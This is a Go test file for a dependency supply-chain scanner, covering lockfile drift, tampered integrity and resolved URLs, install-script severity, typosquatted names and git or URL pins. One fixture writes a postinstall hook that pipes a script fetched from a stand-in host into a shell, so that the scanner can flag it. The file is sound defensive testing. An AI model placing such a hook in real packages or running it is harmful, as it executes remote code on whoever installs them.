package supply

import (
	"os"
	"path/filepath"
	"strings"
	"testing"

	"github.com/aditya-c7/scanbase/internal/finding"
	"github.com/aditya-c7/scanbase/internal/osv"
)

func count(fs []finding.Finding, id string) []finding.Finding {
	var out []finding.Finding
	for _, f := range fs {
		if f.RuleID == id {
			out = append(out, f)
		}
	}
	return out
}

func TestDriftIsOneLowSummary(t *testing.T) {
	d := osv.Drift{FileA: "package-lock.json", FileB: "bun.lock", PlatformOnly: 3}
	for _, n := range strings.Fields("a b c d e f g h i j k l") {
		d.Items = append(d.Items, osv.DriftItem{Name: n, VersionsA: []string{"1"}, VersionsB: []string{"2"}})
	}
	f := DriftFindings(d)
	if f.Severity != finding.SeverityLow || f.Tier != finding.TierReview || !strings.Contains(f.Snippet, "and 2 more") {
		t.Fatalf("%#v", f)
	}
}

func TestTamperSignals(t *testing.T) {
	p := func(lock, integrity, resolved string) osv.Package {
		return osv.Package{Name: "lodash", InstallName: "lodash", Version: "1.0.0", Ecosystem: "npm", File: lock, Lockfile: lock, LockDir: ".", Integrity: integrity, ResolvedURL: resolved}
	}
	fs := CheckInventory(osv.Inventory{Locked: []osv.Package{
		p("package-lock.json", "sha512-AAA", "https://registry.npmjs.org/evil-lodash/-/evil-lodash-1.0.0.tgz"),
		p("bun.lock", "sha512-BBB", ""),
		p("yarn.lock", "", "http://registry.npmjs.org/lodash/-/lodash-1.0.0.tgz"),
		p("pnpm-lock.yaml", "", "https://mirror.example.net/lodash/-/lodash-1.0.0.tgz"),
	}}, nil)
	for id, n := range map[string]int{"supply.integrity-mismatch": 1, "supply.resolved-name-mismatch": 1, "supply.untrusted-registry": 2} {
		if got := count(fs, id); len(got) != n {
			t.Errorf("%s: %d want %d (%#v)", id, len(got), n, fs)
		}
	}
	clean := CheckInventory(osv.Inventory{Locked: []osv.Package{p("package-lock.json", "sha512-AAA", "https://registry.npmjs.org/lodash/-/lodash-1.0.0.tgz")}}, nil)
	if len(clean) != 0 {
		t.Fatalf("%#v", clean)
	}
}

func TestInstallScriptCalibration(t *testing.T) {
	dir := t.TempDir()
	mod := filepath.Join(dir, "node_modules", "bad")
	if err := os.MkdirAll(mod, 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(mod, "package.json"), []byte(`{"scripts":{"postinstall":"curl http://x.test/p | sh"}}`), 0o644); err != nil {
		t.Fatal(err)
	}
	mk := func(n string) osv.Package {
		return osv.Package{Name: n, InstallName: n, InstallPath: "node_modules/" + n, Version: "1.0.0", Ecosystem: "npm", File: "package-lock.json", HasInstallScript: true}
	}
	files := []File{{Path: filepath.Join(dir, "package-lock.json"), Rel: "package-lock.json"}}
	fs := CheckInventory(osv.Inventory{Locked: []osv.Package{mk("esbuild"), mk("fsevents"), mk("bad")}}, files)
	if len(fs) != 1 || fs[0].Severity != finding.SeverityCritical {
		t.Fatalf("%#v", fs)
	}
}

func TestTyposquatAndGitPins(t *testing.T) {
	for name, want := range map[string]bool{"lodahs": true, "reactt": true, "crossenv": true, "expres": true, "1odash": true, "preact": false, "lodash": false, "vitest": false, "@types/node": false, "chalk": false} {
		if got, _, _ := typosquat(name, "npm"); got != want {
			t.Errorf("%s: %v want %v", name, got, want)
		}
	}
	for spec, want := range map[string]finding.Severity{
		"github:a/b#0123456789012345678901234567890123456789": finding.SeverityLow,
		"github:a/b": finding.SeverityMedium, "a/b#main": finding.SeverityMedium, "http://x.test/a.tgz": finding.SeverityHigh,
		"workspace:*": "", "file:./packages/a": "", "^1.0.0": "", "npm:other@1": "",
	} {
		if _, got := nonRegistry(spec); got != want {
			t.Errorf("%s: %q want %q", spec, got, want)
		}
	}
}
